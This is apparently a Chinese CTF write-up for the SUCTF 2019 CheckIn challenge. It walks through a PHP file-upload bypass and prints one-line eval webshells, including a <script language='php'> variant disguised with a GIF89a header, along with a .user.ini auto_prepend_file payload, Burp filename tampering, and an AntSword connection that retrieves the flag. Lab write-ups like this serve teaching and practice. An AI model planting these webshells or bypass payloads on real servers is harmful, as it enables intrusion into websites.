---
title: "[SUCTF 2019] CheckIn：.user.ini + auto_prepend_file 绕过 <? 过滤，图片马拿 flag"
date: 2026-12-10 14:31:38 +0800
categories: [CTF竞赛]
tags: [文件上传, .user.ini, auto_prepend_file, 图片马, 蚁剑, SUCTF]
---

一道文件上传绕过的经典题，考点是 .user.ini + auto_prepend_file。绕过分六步：直接传 a.php 木马不行；传正常 jpg 提示内容不能有 <?，图片马被拦；换成 <script language='php'>@eval(...) 短标签木马改 .jpg 上传成功，但没被当 PHP 解析，蚁剑连上数据为空；试 .htaccess 加 GIF 幻数能过图片检测但文件被破坏没法用；最后传 .user.ini，内容写 GIF89a 加 auto_prepend_file=a.jpg，bp 改文件名放行——前提是服务器开 CGI/FastCGI 且上传目录有 index.php，这样 index.php 执行时会自动包含 a.jpg。蚁剑连接要注意 URL 要带上提示里的 uploads/<目录>/index.php 完整路径，否则连不上，根目录拿到 flag{4c6bf812-9da4-45ba-8ac5-0abfb1a18cbd}。文中 10 张截图逐步对应每次上传/报错/成功，短标签木马为什么能绕过 <? 检测、.htaccess 为什么被破坏、.user.ini 两个配置项的区别都讲清楚了，适合当文件上传绕过的完整复现样本。
![image-20261128205118-wm6re1w](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261128205118-wm6re1w.png)
![image-20261128205603-uy59wl0](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261128205603-uy59wl0.png)
1.上传一句户木马文件a.php
```
<?php eval($_POST['zyy']);?><?php eval($_POST['zyy']);?>
```
![image-20261129084638-79nx6zr](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084638-79nx6zr.png)
爆破其他可支持的 php 文件后缀无果。
2. 上传正常的jpg文件，提示内容不能有<?。本来打算上传图片马，但是有过滤
![image-20261129084646-qadu6cc](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084646-qadu6cc.png)
3.可以改成下面的图片马：
```
<script language='php'>@eval($_POST['cmd']);</script>
```
修改后缀为.jpg上传
![image-20261129084706-xb5v91l](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084706-xb5v91l.png)
4.添加文件头后上传
```
GIF89a<script language='php'>@eval($_POST['zyy']);</script>
```
![image-20261129084718-zyl1sxw](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084718-zyl1sxw.png)
上传成功 放入蚁剑 测试连接数据为空 因为没有以php格式运行
5..尝试上传 .htaccess 文件，发现存在检测是否为图片的机制。
通过加入 GIF 文件幻数后成功绕过检测图片的机制，但是这样的话 ".htaccess" 被破坏，无法利用。
6.尝试上传 ".user.ini" 文件
利用 .user.ini 的前提是 服务器 开启了 CGI 或者 FastCGI，并且上传文件的存储路径下有 index.php 等可执行文件
.user.ini 中有两个配置：auto_prepend_file 和 auto_append_file。这两个配置的意思就是：我们指定一个文件（如 1.jpg），那么该文件就会被包含在要执行的 PHP 文件中（如 index.php），相当于在 index.php 中插入一句：require(./1.jpg);。这两个设置的区别只是在于 auto_prepend_file 是在文件前插入，auto_append_file 在文件最后插入。
上传b.txt文件 内容为
```
GIF89a
auto_prepend_file=a.jpg
```
bp抓包修改文件名为.user.ini
![image-20261129084743-2uuguav](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084743-2uuguav.png)
放行 上传成功
![image-20261129084750-8hciidm](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084750-8hciidm.png)
7.蚁剑连接
这里需要注意一下url格式
网址为http://72677aa1-8445-4c70-bc3f-fe7677825c71.node5.buuoj.cn:81/index.php
页面提示信息为Your dir uploads/17ac2685d5d5a6c401e7f5b28a603095
蚁剑中url地址应为
http://72677aa1-8445-4c70-bc3f-fe7677825c71.node5.buuoj.cn:81/ uploads/17ac2685d5d5a6c401e7f5b28a603095/index.php
![image-20261129084809-7g7zn2o](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084809-7g7zn2o.png)
连接成功 添加数据 双击打开条目 在根目录下找到了flag
![image-20261129084816-8pgeok3](https://toxic1-sudo.github.io/assets/posts/suctf2019-checkin-user-ini/image-20261129084816-8pgeok3.png)
即flag{4c6bf812-9da4-45ba-8ac5-0abfb1a18cbd}
